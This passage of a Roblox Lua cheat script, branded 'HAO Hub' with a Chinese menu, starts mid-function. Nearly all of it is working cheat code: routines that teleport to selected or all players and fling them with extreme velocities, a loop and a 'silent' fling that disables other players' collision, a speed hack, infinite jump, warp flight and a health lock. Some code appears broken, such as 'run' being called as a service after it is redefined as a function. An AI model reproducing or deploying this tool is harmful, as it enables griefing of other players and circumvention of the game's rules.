                return
            end
            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)
            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps
            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    _G.LSConfig = {
        playernamedied = "",
        dropdown = {},
        AutoRefresh = false,
        RefreshInterval = 5,
        NameType = "用户名",
    }
end)

run(function()
    _G.LSServices = {
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        Workspace = game:GetService("Workspace"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    _G.LSUtils = {
        shuaxinlb = function(zji)
            local LS      = _G.LSConfig
            local Players = _G.LSServices.Players
            LS.dropdown = {"所有人"}
            if zji == true then
                for _, player in pairs(Players:GetPlayers()) do
                    if LS.NameType == "昵称" then
                        table.insert(LS.dropdown, player.DisplayName)
                    else
                        table.insert(LS.dropdown, player.Name)
                    end
                end
            else
                local lp = Players.LocalPlayer
                for _, player in pairs(Players:GetPlayers()) do
                    if player ~= lp then
                        if LS.NameType == "昵称" then
                            table.insert(LS.dropdown, player.DisplayName)
                        else
                            table.insert(LS.dropdown, player.Name)
                        end
                    end
                end
            end
        end,
        getPlayerByName = function(name)
            local LS      = _G.LSConfig
            local Players = _G.LSServices.Players
            if name == "所有人" then return nil end
            local targetPlayer = nil
            if LS.NameType == "昵称" then
                for _, player in pairs(Players:GetPlayers()) do
                    if player.DisplayName == name then
                        targetPlayer = player
                        break
                    end
                end
            else
                targetPlayer = Players:FindFirstChild(name)
            end
            if not targetPlayer then
                for _, player in pairs(Players:GetPlayers()) do
                    if player.Name == name or player.DisplayName == name then
                        targetPlayer = player
                        break
                    end
                end
            end
            return targetPlayer
        end,
        startAutoRefresh = function(dropdownElement)
            _G.LSConfig.AutoRefresh = true
            task.spawn(function()
                while _G.LSConfig.AutoRefresh do
                    task.wait(_G.LSConfig.RefreshInterval)
                    pcall(function()
                        if _G.LSConfig.AutoRefresh then
                            _G.LSUtils.shuaxinlb(true)
                            if dropdownElement then
                                dropdownElement:SetOptions(_G.LSConfig.dropdown)
                            end
                        end
                    end)
                end
            end)
        end,
        stopAutoRefresh = function()
            _G.LSConfig.AutoRefresh = false
        end,

        getPlrPos = function(p)
            if not p then return nil end
            local ch = p.Character
            if ch then
                local part = ch:FindFirstChild("HumanoidRootPart")
                    or ch:FindFirstChild("UpperTorso")
                    or ch:FindFirstChild("Torso")
                    or ch:FindFirstChild("Head")
                if part and part.Position.Magnitude > 1 then
                    return part.Position
                end
            end
            local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
            if ap and typeof(ap) == "Vector3" then
                return ap
            end
            return nil
        end,

        teleportToPosition = function(targetPos, offsetY)
            if not targetPos then return false end
            offsetY = offsetY or 3
            local dest = targetPos + Vector3.new(0, offsetY, 0)
            _G.FlyTo(dest)
            return true
        end
    }
end)

run(function()
    _G.LSFling = {
        GetPlayer = function(Name, Player, AllBool)
            local Players = _G.LSServices.Players
            Name = Name:lower()
            if Name == "all" or Name == "others" or Name == "所有人" then
                AllBool = true
                return nil, AllBool
            elseif Name == "random" then
                local GetPlayers = Players:GetPlayers()
                if table.find(GetPlayers, Player) then
                    table.remove(GetPlayers, table.find(GetPlayers, Player))
                end
                if #GetPlayers == 0 then return nil, AllBool end
                return GetPlayers[math.random(#GetPlayers)], AllBool
            elseif Name ~= "random" and Name ~= "all" and Name ~= "others" and Name ~= "所有人" then
                for _, x in next, Players:GetPlayers() do
                    if x ~= Player then
                        if x.Name:lower():match("^" .. Name) then
                            return x, AllBool
                        elseif x.DisplayName:lower():match("^" .. Name) then
                            return x, AllBool
                        end
                    end
                end
            end
            return nil, AllBool
        end,

        SkidFling = function(TargetPlayer, Player, AllBool, Message)
            local Workspace = _G.LSServices.Workspace
            local LS        = _G.LSConfig

            if not TargetPlayer then return end

            local targetPos = _G.LSUtils.getPlrPos(TargetPlayer)
            if not targetPos then
                for _ = 1, 20 do
                    task.wait(0.1)
                    targetPos = _G.LSUtils.getPlrPos(TargetPlayer)
                    if targetPos then break end
                end
            end

            if targetPos then
                local myChr = Player.Character
                local myHrp = myChr and myChr:FindFirstChild("HumanoidRootPart")
                if myHrp then
                    local dist = (myHrp.Position - targetPos).Magnitude
                    if dist > 60 then
                        _G.LSUtils.teleportToPosition(targetPos, 3)
                        task.wait(0.15)
                    end
                else
                    _G.LSUtils.teleportToPosition(targetPos, 3)
                    task.wait(0.15)
                end
            end

            local Character  = Player.Character
            local Humanoid   = Character and Character:FindFirstChildOfClass("Humanoid")
            local RootPart   = Humanoid and Humanoid.RootPart
            local TCharacter = TargetPlayer.Character
            local THumanoid
            local TRootPart
            local THead
            local Accessory
            local Handle
            if TCharacter and TCharacter:FindFirstChildOfClass("Humanoid") then
                THumanoid = TCharacter:FindFirstChildOfClass("Humanoid")
            end
            if THumanoid and THumanoid.RootPart then
                TRootPart = THumanoid.RootPart
            end
            if TCharacter and TCharacter:FindFirstChild("Head") then
                THead = TCharacter.Head
            end
            if TCharacter and TCharacter:FindFirstChildOfClass("Accessory") then
                Accessory = TCharacter:FindFirstChildOfClass("Accessory")
            end
            if Accessory and Accessory:FindFirstChild("Handle") then
                Handle = Accessory.Handle
            end

            if Character and Humanoid and RootPart then
                if RootPart.Velocity.Magnitude < 50 then
                    getgenv().OldPos = RootPart.CFrame
                end

                if THumanoid and THumanoid.Sit and not AllBool then
                    return Message("玩家消失", "已停止", 5)
                end

                if THead then
                    Workspace.CurrentCamera.CameraSubject = THead
                elseif not THead and Handle then
                    Workspace.CurrentCamera.CameraSubject = Handle
                elseif THumanoid and TRootPart then
                    Workspace.CurrentCamera.CameraSubject = THumanoid
                end

                if not TCharacter or not TCharacter:FindFirstChildWhichIsA("BasePart") then
                    return
                end

                local FPos = function(BasePart, Pos, Ang)
                    RootPart.CFrame = CFrame.new(BasePart.Position) * Pos * Ang
                    Character:SetPrimaryPartCFrame(CFrame.new(BasePart.Position) * Pos * Ang)
                    RootPart.Velocity = Vector3.new(9e7, 9e7 * 10, 9e7)
                    RootPart.RotVelocity = Vector3.new(9e8, 9e8, 9e8)
                end

                local SFBasePart = function(BasePart)
                    local TimeToWait = 2
                    local Time       = tick()
                    local Angle      = 0
                    repeat
                        if RootPart and THumanoid then
                            if BasePart.Velocity.Magnitude < 50 then
                                Angle = Angle + 100
                                FPos(BasePart, CFrame.new(0, 1.5, 0) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(2.25, 1.5, -2.25) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(-2.25, -1.5, 2.25) + THumanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, 0) + THumanoid.MoveDirection, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0) + THumanoid.MoveDirection, CFrame.Angles(math.rad(Angle), 0, 0))
                                task.wait()
                            else
                                FPos(BasePart, CFrame.new(0, 1.5, THumanoid.WalkSpeed), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, -THumanoid.WalkSpeed), CFrame.Angles(0, 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, THumanoid.WalkSpeed), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, TRootPart.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, -TRootPart.Velocity.Magnitude / 1.25), CFrame.Angles(0, 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, 1.5, TRootPart.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(0, 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(-90), 0, 0))
                                task.wait()
                                FPos(BasePart, CFrame.new(0, -1.5, 0), CFrame.Angles(0, 0, 0))
                                task.wait()
                            end
                        else
                            break
                        end
                    until BasePart.Velocity.Magnitude > 500 or BasePart.Parent ~= TargetPlayer.Character or TargetPlayer.Parent ~= _G.LSServices.Players or not TargetPlayer.Character == TCharacter or THumanoid.Sit or Humanoid.Health <= 0 or tick() > Time + TimeToWait
                end

                Workspace.FallenPartsDestroyHeight = 0 / 0
                local BV = Instance.new("BodyVelocity")
                BV.Name = "EpixVel"
                BV.Parent = RootPart
                BV.Velocity = Vector3.new(9e8, 9e8, 9e8)
                BV.MaxForce = Vector3.new(1 / 0, 1 / 0, 1 / 0)
                Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)

                if TRootPart and THead then
                    if (TRootPart.CFrame.p - THead.CFrame.p).Magnitude > 5 then
                        SFBasePart(THead)
                    else
                        SFBasePart(TRootPart)
                    end
                elseif TRootPart and not THead then
                    SFBasePart(TRootPart)
                elseif not TRootPart and THead then
                    SFBasePart(THead)
                elseif not TRootPart and not THead and Accessory and Handle then
                    SFBasePart(Handle)
                else
                    BV:Destroy()
                    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
                    return Message("HAO Hub", "已开/关", 5)
                end

                BV:Destroy()
                Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
                Workspace.CurrentCamera.CameraSubject = Humanoid
                Workspace.FallenPartsDestroyHeight = getgenv().FPDH

                task.wait(0.1)
            else
                return Message("玩家消失", "已停止", 5)
            end
        end
    }
end)

run(function()
    _G.LSUI = {}
end)

local LS          = _G.LSConfig
local Utils       = _G.LSUtils
local Services    = _G.LSServices
local Fling       = _G.LSFling
local Players     = Services.Players
local LocalPlayer = Services.LocalPlayer
Utils.shuaxinlb(true)
local PlayersDropdown = nil
about:Dropdown({
    Title = "选择玩家显示名称类型",
    Values = {"用户名", "昵称"},
    Value = LS.NameType,
    Callback = function(value)
        LS.NameType = value
        Utils.shuaxinlb(true)
        if PlayersDropdown then
            PlayersDropdown:SetOptions(LS.dropdown)
            if LS.playernamedied and LS.playernamedied ~= "" and LS.playernamedied ~= "所有人" then
                local targetPlayer = Utils.getPlayerByName(LS.playernamedied)
                if targetPlayer then
                    local newDisplayName = LS.NameType == "昵称" and targetPlayer.DisplayName or targetPlayer.Name
                    for _, option in ipairs(LS.dropdown) do
                        if option == newDisplayName then
                            PlayersDropdown:SetValue(option)
                            LS.playernamedied = option
                            break
                        end
                    end
                end
            end
        end
    end
})
PlayersDropdown = about:Dropdown({
    Title = "选择玩家",
    Values = LS.dropdown,
    Value = LS.playernamedied,
    Callback = function(v)
        LS.playernamedied = v
    end
})
about:Button({
    Title = "刷新玩家列表",
    Callback = function()
        Utils.shuaxinlb(true)
        PlayersDropdown:SetOptions(LS.dropdown)
    end
})
about:Toggle({
    Title = "自动刷新玩家列表",
    Default = false,
    Callback = function(state)
        if state then
            Utils.startAutoRefresh(PlayersDropdown)
        else
            Utils.stopAutoRefresh()
        end
    end
})
about:Input({
    Title = "刷新间隔(秒)",
    Value = tostring(LS.RefreshInterval),
    PlaceholderText = "5",
    ClearTextOnFocus = false,
    Callback = function(v)
        local num = tonumber(v)
        if num and num > 0 then
            LS.RefreshInterval = num
        end
    end
})
about:Button({
    Title = "甩飞一次",
    Callback = function()
        if LS.playernamedied == nil then return end
        local Targets = {}
        if LS.playernamedied == "所有人" then
            for _, player in pairs(Players:GetPlayers()) do
                if player ~= Players.LocalPlayer then
                    table.insert(Targets, player.Name)
                end
            end
        else
            local targetPlayer = Utils.getPlayerByName(LS.playernamedied)
            if targetPlayer then
                table.insert(Targets, targetPlayer.Name)
            else
                table.insert(Targets, LS.playernamedied)
            end
        end
        if #Targets == 0 then
            XPHUBNotification:Notification({
                Title = "HAO Hub",
                Text = "没有可甩飞的玩家",
                Icon = "rbxassetid://18941716391",
                Duration = 3
            })
            return
        end
        local Player  = Players.LocalPlayer
        local AllBool = false
        local Message = function(_Title, _Text, Time)
            XPHUBNotification:Notification({
                Title = _Title,
                Text = _Text,
                Icon = "rbxassetid://18941716391",
                Duration = Time
            })
        end
        if Targets[1] then
            for _, x in next, Targets do
                local p, ab = Fling.GetPlayer(x, Player, AllBool)
                AllBool = ab
            end
        else
            return
        end

        if AllBool then
            for _, x in next, Players:GetPlayers() do
                if x ~= Player then
                    Fling.SkidFling(x, Player, AllBool, Message)
                end
            end
        end
        for _, x in next, Targets do
            local TPlayer, ab = Fling.GetPlayer(x, Player, AllBool)
            AllBool = ab
            if TPlayer and TPlayer ~= Player then
                Fling.SkidFling(TPlayer, Player, AllBool, Message)
            elseif not TPlayer and not AllBool then
                Message("未获取到玩家或工具", "已停止", 5)
            end
        end
    end
})
about:Toggle({
    Title = "循环甩飞",
    Default = false,
    Callback = function(state)
        if LS.playernamedied == nil then return end
        getgenv().autofling = state
        task.spawn(function()
            while getgenv().autofling do
                pcall(function()
                    local Targets = {}
                    if LS.playernamedied == "所有人" then
                        for _, player in pairs(Players:GetPlayers()) do
                            if player ~= Players.LocalPlayer then
                                table.insert(Targets, player.Name)
                            end
                        end
                    else
                        local targetPlayer = Utils.getPlayerByName(LS.playernamedied)
                        if targetPlayer then
                            table.insert(Targets, targetPlayer.Name)
                        else
                            table.insert(Targets, LS.playernamedied)
                        end
                    end
                    if #Targets == 0 then return end
                    local Player  = Players.LocalPlayer
                    local AllBool = false
                    if Targets[1] then
                        for _, x in next, Targets do
                            local p, ab = Fling.GetPlayer(x, Player, AllBool)
                            AllBool = ab
                        end
                    else
                        return
                    end

                    if AllBool then
                        for _, x in next, Players:GetPlayers() do
                            if x ~= Player then
                                Fling.SkidFling(x, Player, AllBool, function() end)
                            end
                        end
                    end
                    for _, x in next, Targets do
                        local TPlayer, ab = Fling.GetPlayer(x, Player, AllBool)
                        AllBool = ab
                        if TPlayer and TPlayer ~= Player then
                            Fling.SkidFling(TPlayer, Player, AllBool, function() end)
                        end
                    end
                end)
                task.wait(0.2)
            end
        end)
    end
})
about:Divider()
local silentFlingEnabled = false
local flingStrength      = 50000
local flingRange         = 30
about:Toggle({
    Title = "静默甩飞",
    Value = false,
    Callback = function(state)
        silentFlingEnabled = state
        WindUI:Notify({ Title = "静默甩飞", Content = state and "已开启" or "已关闭", Duration = 2 })
    end
})
about:Slider({
    Title = "甩飞力度",
    Value = { Min = 10000, Max = 200000, Default = 30000 },
    Callback = function(val)
        flingStrength = val
    end
})
about:Slider({
    Title = "甩飞范围",
    Value = { Min = 10, Max = 200, Default = 30 },
    Callback = function(val)
        flingRange = val
    end
})
do
    local RunService  = game:GetService("RunService")
    local Players     = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    task.spawn(function()
        while true do
            RunService.Heartbeat:Wait()
            if not silentFlingEnabled then
                continue
            end

            local char = LocalPlayer.Character
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            local hrp  = char and char:FindFirstChild("HumanoidRootPart")
            if hum and hrp then
                hum.PlatformStand = false
                hum.Sit = false
                hum.AutoRotate = true
                local state = hum:GetState()
                if state == Enum.HumanoidStateType.Physics or
                    state == Enum.HumanoidStateType.FallingDown or
                    state == Enum.HumanoidStateType.Ragdoll then
                    hum:ChangeState(Enum.HumanoidStateType.GettingUp)
                end
            end

            if hrp and hum then
                local currentVel = hrp.AssemblyLinearVelocity
                hum:ChangeState(Enum.HumanoidStateType.Running)
                local safeY = math.clamp(currentVel.Y, -100, 100)
                hrp.AssemblyAngularVelocity = Vector3.new(flingStrength, flingStrength, flingStrength)
                hrp.AssemblyLinearVelocity = Vector3.new(currentVel.X * 1.5, safeY + 20, currentVel.Z * 1.5)
                RunService.RenderStepped:Wait()
                if hrp then
                    hrp.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
                    hrp.AssemblyLinearVelocity = Vector3.new(currentVel.X * 1.2, safeY, currentVel.Z * 1.2)
                end
            end

            local myPos = hrp and hrp.Position or Vector3.new()
            for _, other in ipairs(Players:GetPlayers()) do
                if other ~= LocalPlayer and other.Character then
                    local otherHrp = other.Character:FindFirstChild("HumanoidRootPart")
                    if otherHrp then
                        local dist = (otherHrp.Position - myPos).Magnitude
                        if dist <= flingRange then
                            for _, part in ipairs(other.Character:GetDescendants()) do
                                if part:IsA("BasePart") then
                                    part.CanCollide = false
                                end
                            end
                            otherHrp.AssemblyAngularVelocity = Vector3.new(flingStrength * 1.5, flingStrength * 1.5, flingStrength * 1.5)
                            otherHrp.AssemblyLinearVelocity = (otherHrp.Position - myPos).Unit * flingStrength / 100 + Vector3.new(0, 50, 0)
                        end
                    end
                end
            end
        end
    end)
end

    local about = DS:Tab({ Title = "玩家", Icon = "user" })
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local config = {
        Enabled = false,
        Speed = 200,
        Connection = nil
    }

    local function getCharacter()
        return LocalPlayer and LocalPlayer.Character
    end

    local function getHumanoid()
        local char = getCharacter()
        return char and char:FindFirstChildOfClass("Humanoid")
    end

    local function getRootPart()
        local char = getCharacter()
        return char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso"))
    end

    local function startMoveLoop()
        if config.Connection then config.Connection:Disconnect() end

        config.Connection = RunService.Heartbeat:Connect(function()
            if not config.Enabled then return end

            local hum = getHumanoid()
            local root = getRootPart()

            if not hum or not root or hum.Health <= 0 then return end

            local moveDir = hum.MoveDirection
            if moveDir.Magnitude > 0 then
                local speedFactor = config.Speed * 0.1

                if speedFactor > 4 then speedFactor = 4 end

                root.CFrame = root.CFrame + (moveDir * speedFactor)

                pcall(function()
                    root.AssemblyLinearVelocity = moveDir * config.Speed
                end)
            end
        end)
    end

    local function stopMoveLoop()
        if config.Connection then
            config.Connection:Disconnect()
            config.Connection = nil
        end
        local root = getRootPart()
        if root then
            pcall(function() root.AssemblyLinearVelocity = Vector3.zero end)
        end
    end

    about:Toggle({
        Title = "修改移速",
        Default = false,
        Callback = function(Value)
            config.Enabled = Value
            if Value then
                startMoveLoop()
            else
                stopMoveLoop()
            end
        end
    })

    about:Slider({
        Title = "设置移速",
        Value = { Min = 16, Max = 600, Default = 200 },
        Callback = function(Value)
            config.Speed = Value
        end
    })

    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(1)
        if config.Enabled then
            stopMoveLoop()
            startMoveLoop()
        end
    end)
end)

    about:Divider()
run = function(func) func() end
run(function()
    _G.Jump = {
        Enabled = false,
        JumpPower = 50,
        Mode = "CFrame",
        Multiplier = 1,
        InfJ = false,
        Connection = nil,
        InfJConnection = nil,
        JumpRequestConnection = nil
    }

    local Players          = game:GetService("Players")
    local UserInputService = game:GetService("UserInputService")
    local RunService       = game:GetService("RunService")
    local LocalPlayer      = Players.LocalPlayer

    local function getCharacter()
        if LocalPlayer and LocalPlayer.Character then
            return LocalPlayer.Character
        end
        return nil
    end

    local function getHumanoid()
        local char = getCharacter()
        if char then
            return char:FindFirstChildOfClass("Humanoid")
        end
        return nil
    end

    local function getRootPart()
        local char = getCharacter()
        if char then
            return char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
        end
        return nil
    end

    local function checkGrounded()
        local humanoid = getHumanoid()
        if humanoid then
            return humanoid:GetState() == Enum.HumanoidStateType.Landed or
                humanoid:GetState() == Enum.HumanoidStateType.Running or
                    humanoid:GetState() == Enum.HumanoidStateType.Walking
        end
        return false
    end

    local function performJump()
        local humanoid = getHumanoid()
        local rootPart = getRootPart()
        if not humanoid or not rootPart or humanoid.Health <= 0 then return end
        local jumpHeight = _G.Jump.JumpPower * _G.Jump.Multiplier * 0.1
        rootPart.CFrame = rootPart.CFrame + Vector3.new(0, jumpHeight, 0)
    end

    local function setupJumpRequest()
        if _G.Jump.JumpRequestConnection then
            _G.Jump.JumpRequestConnection:Disconnect()
            _G.Jump.JumpRequestConnection = nil
        end

        if not _G.Jump.Enabled then return end
        _G.Jump.JumpRequestConnection = UserInputService.JumpRequest:Connect(function()
            if not _G.Jump.Enabled then return end
            local humanoid = getHumanoid()
            if not humanoid or humanoid.Health <= 0 then return end
            if not _G.Jump.InfJ then
                if not checkGrounded() then return end
            end

            performJump()
        end)
    end

    local function startJumpLoop()
        if _G.Jump.Connection then
            _G.Jump.Connection:Disconnect()
            _G.Jump.Connection = nil
        end

        if not _G.Jump.Enabled then return end
        setupJumpRequest()
    end

    local function stopJumpLoop()
        if _G.Jump.Connection then
            _G.Jump.Connection:Disconnect()
            _G.Jump.Connection = nil
        end

        if _G.Jump.InfJConnection then
            _G.Jump.InfJConnection:Disconnect()
            _G.Jump.InfJConnection = nil
        end

        if _G.Jump.JumpRequestConnection then
            _G.Jump.JumpRequestConnection:Disconnect()
            _G.Jump.JumpRequestConnection = nil
        end
    end
    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(1)
        if _G.Jump.Enabled then
            stopJumpLoop()
            startJumpLoop()
        end
    end)

    _G.JumpFunctions = {
        start = startJumpLoop,
        stop = stopJumpLoop
    }
end)

run(function()
    about:Toggle({
        Title = "开启/关闭跳跃",
        Default = false,
        Callback = function(Value)
            _G.Jump.Enabled = Value
            if Value then
                _G.JumpFunctions.start()
            else
                _G.JumpFunctions.stop()
            end
        end
    })
    about:Slider({
        Title = "设置跳跃高度",
        Value = { Min = 50, Max = 400, Default = 50 },
        Callback = function(Value)
            _G.Jump.JumpPower = Value
        end
    })
    about:Slider({
        Title = "设置跳跃倍数",
        Value = { Min = 1, Max = 10, Default = 1 },
        Callback = function(Value)
            _G.Jump.Multiplier = Value
        end
    })
    about:Toggle({
        Title = "无限跳跃",
        Default = false,
        Callback = function(Value)
            _G.Jump.InfJ = Value
        end
    })
end)

    about:Divider()
local flyConfig = {
    isWarpFlying = false,
    flySpeed = 30,
    microStepConn = nil,
    healthLockConn = nil,
    diedConn = nil,
    MICRO_STEP_INTERVAL = 0.001,
    MAX_STEP_SIZE = 10,
    hrp = nil,
    hum = nil,
    showQuickSwitch = false,
    lockQuickSwitch = false,
    savedQuickPosition = UDim2.new(0, 10, 0.5, -25),
    flightMode = "传送"
}

local ControlModule     = require(lp.PlayerScripts:WaitForChild("PlayerModule")):GetControls()
local quickGui          = nil
local quickButton       = nil
local rainbowConnection = nil
run = function(func) func() end
run(function()
    _G.FlyConfig = {
        flyToggle = false,
        flySpeed = 30,
        flying = false,
        connections = {}
    }
end)

run(function()
    _G.FlyServices = {
        UserInputService = game:GetService("UserInputService"),
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        Workspace = game:GetService("Workspace"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    local Players          = _G.FlyServices.Players
    local UserInputService = _G.FlyServices.UserInputService
    local RunService       = _G.FlyServices.RunService
    local Workspace        = _G.FlyServices.Workspace
    local LocalPlayer      = _G.FlyServices.LocalPlayer
    local config           = _G.FlyConfig

    local function cleanUp()
        config.flying = false
        for _, conn in pairs(config.connections) do
            if conn then conn:Disconnect() end
        end
        config.connections = {}
        local char = LocalPlayer.Character
        if char then
            local humanoid = char:FindFirstChildOfClass("Humanoid")
            local root     = char:FindFirstChild("HumanoidRootPart")
            if humanoid then humanoid.PlatformStand = false end
            if root then
                for _, v in ipairs({"BodyVelocity", "BodyGyro"}) do
                    local part = root:FindFirstChild(v)
                    if part then part:Destroy() end
                end
            end
        end
        Workspace.CurrentCamera.CameraType = Enum.CameraType.Custom
    end

    local function setupFly()
        local char = LocalPlayer.Character
        if not char then return end
        local root     = char:WaitForChild("HumanoidRootPart")
        local humanoid = char:FindFirstChildOfClass("Humanoid")
        if not root or not humanoid then return end
        local bv = Instance.new("BodyVelocity")
        bv.Parent = root
        bv.MaxForce = Vector3.new(9e9, 9e9, 9e9)
        local bg = Instance.new("BodyGyro")
        bg.Parent = root
        bg.MaxTorque = Vector3.new(9e9, 9e9, 9e9)
        bg.P = 9e4
        local CONTROL = {F = 0, B = 0, L = 0, R = 0, Q = 0, E = 0}
        config.connections.keyDown = UserInputService.InputBegan:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.Keyboard then
                local key = input.KeyCode.Name
                if key == "W" then CONTROL.F = config.flySpeed
                elseif key == "S" then CONTROL.B = -config.flySpeed
                elseif key == "A" then CONTROL.L = -config.flySpeed
                elseif key == "D" then CONTROL.R = config.flySpeed
                elseif key == "E" then CONTROL.Q = config.flySpeed * 2
                elseif key == "Q" then CONTROL.E = -config.flySpeed * 2
                end
            end
        end)

        config.connections.keyUp = UserInputService.InputEnded:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.Keyboard then
                local key = input.KeyCode.Name
                if key == "W" then CONTROL.F = 0
                elseif key == "S" then CONTROL.B = 0
                elseif key == "A" then CONTROL.L = 0
                elseif key == "D" then CONTROL.R = 0
                elseif key == "E" then CONTROL.Q = 0
                elseif key == "Q" then CONTROL.E = 0
                end
            end
        end)

        if UserInputService.TouchEnabled then
            local controlModule = require(LocalPlayer.PlayerScripts:WaitForChild("PlayerModule"):WaitForChild("ControlModule"))
            config.connections.render = RunService.RenderStepped:Connect(function()
                local direction = controlModule:GetMoveVector()
                bv.Velocity = (Workspace.CurrentCamera.CFrame.RightVector * direction.X -
                    Workspace.CurrentCamera.CFrame.LookVector * direction.Z) * config.flySpeed
                bg.CFrame = Workspace.CurrentCamera.CoordinateFrame
            end)
        else
            config.connections.render = RunService.RenderStepped:Connect(function()
                local cam     = Workspace.CurrentCamera
                local moveVec = (cam.CFrame.lookVector * (CONTROL.F + CONTROL.B)) +
                    ((cam.CFrame * CFrame.new(CONTROL.L + CONTROL.R,
                        (CONTROL.F + CONTROL.B + CONTROL.Q + CONTROL.E) * 0.2, 0).p) - cam.p)
                bv.Velocity = moveVec
                bg.CFrame = cam.CoordinateFrame
            end)
        end
        humanoid.PlatformStand = true
        Workspace.CurrentCamera.CameraType = Enum.CameraType.Track
        config.flying = true
    end
    _G.FlyModule = {
        cleanUp = cleanUp,
        setupFly = setupFly,
        setSpeed = function(speed)
            config.flySpeed = speed
        end,
        getState = function()
            return config.flyToggle
        end
    }
end)

local function clearFlyRes()
    pcall(function()
        if flyConfig.microStepConn then task.cancel(flyConfig.microStepConn); flyConfig.microStepConn = nil end
        if flyConfig.healthLockConn then task.cancel(flyConfig.healthLockConn); flyConfig.healthLockConn = nil end
        if flyConfig.diedConn then flyConfig.diedConn:Disconnect(); flyConfig.diedConn = nil end
        if flyConfig.hrp and flyConfig.hum then flyConfig.hum:ChangeState(Enum.HumanoidStateType.Running) end
    end)
end

local function microStepLoop()
    local hrp       = flyConfig.hrp
    local targetPos = hrp.Position
    local lastTime  = tick()
    while flyConfig.isWarpFlying do
        local now      = tick()
        local dt       = math.min(now - lastTime, 0.1)
        lastTime = now
        local mv       = ControlModule:GetMoveVector()
        local cf       = workspace.CurrentCamera.CFrame
        local moveDir  = (cf.LookVector * -mv.Z) + (cf.RightVector * mv.X)
        local vertical = 0
        if uis:IsKeyDown(Enum.KeyCode.Space) then vertical = 1
        elseif uis:IsKeyDown(Enum.KeyCode.LeftControl) then vertical = -1 end
        local totalDelta = (moveDir + Vector3.new(0, vertical, 0)) * flyConfig.flySpeed * dt
        targetPos = targetPos + totalDelta
        local currentPos = hrp.Position
        local remaining  = targetPos - currentPos
        local distance   = remaining.Magnitude
        if distance > 0 then
            local steps   = math.ceil(distance / flyConfig.MAX_STEP_SIZE)
            local stepVec = remaining / steps
            for i = 1, steps do
                if not flyConfig.isWarpFlying then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        else
            hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
            hrp.Velocity = Vector3.zero
        end
        if flyConfig.hum then flyConfig.hum:ChangeState(Enum.HumanoidStateType.Climbing) end
        task.wait(flyConfig.MICRO_STEP_INTERVAL)
    end
end

local function healthLockLoop()
    while flyConfig.isWarpFlying do
        if flyConfig.hum and flyConfig.hum.Health < flyConfig.hum.MaxHealth then
            flyConfig.hum.Health = flyConfig.hum.MaxHealth
        end
        run.Heartbeat:Wait()
    end
end

local function onDied()
    if flyConfig.hum and flyConfig.isWarpFlying then
        flyConfig.hum.Health = flyConfig.hum.MaxHealth
        flyConfig.hum:ChangeState(Enum.HumanoidStateType.Running)
        pcall(function() flyConfig.hum.Parent = lp.Character end)
    end
end

function startWarpFly()
    if flyConfig.isWarpFlying then return end

    if _G.FlyConfig.flying then
        stopBodyFly()
    end
    local char = lp.Character
    if not char then return end
    flyConfig.hrp = char:FindFirstChild("HumanoidRootPart")
    flyConfig.hum = char:FindFirstChild("Humanoid")
    if not flyConfig.hrp or not flyConfig.hum then return end
    flyConfig.isWarpFlying = true
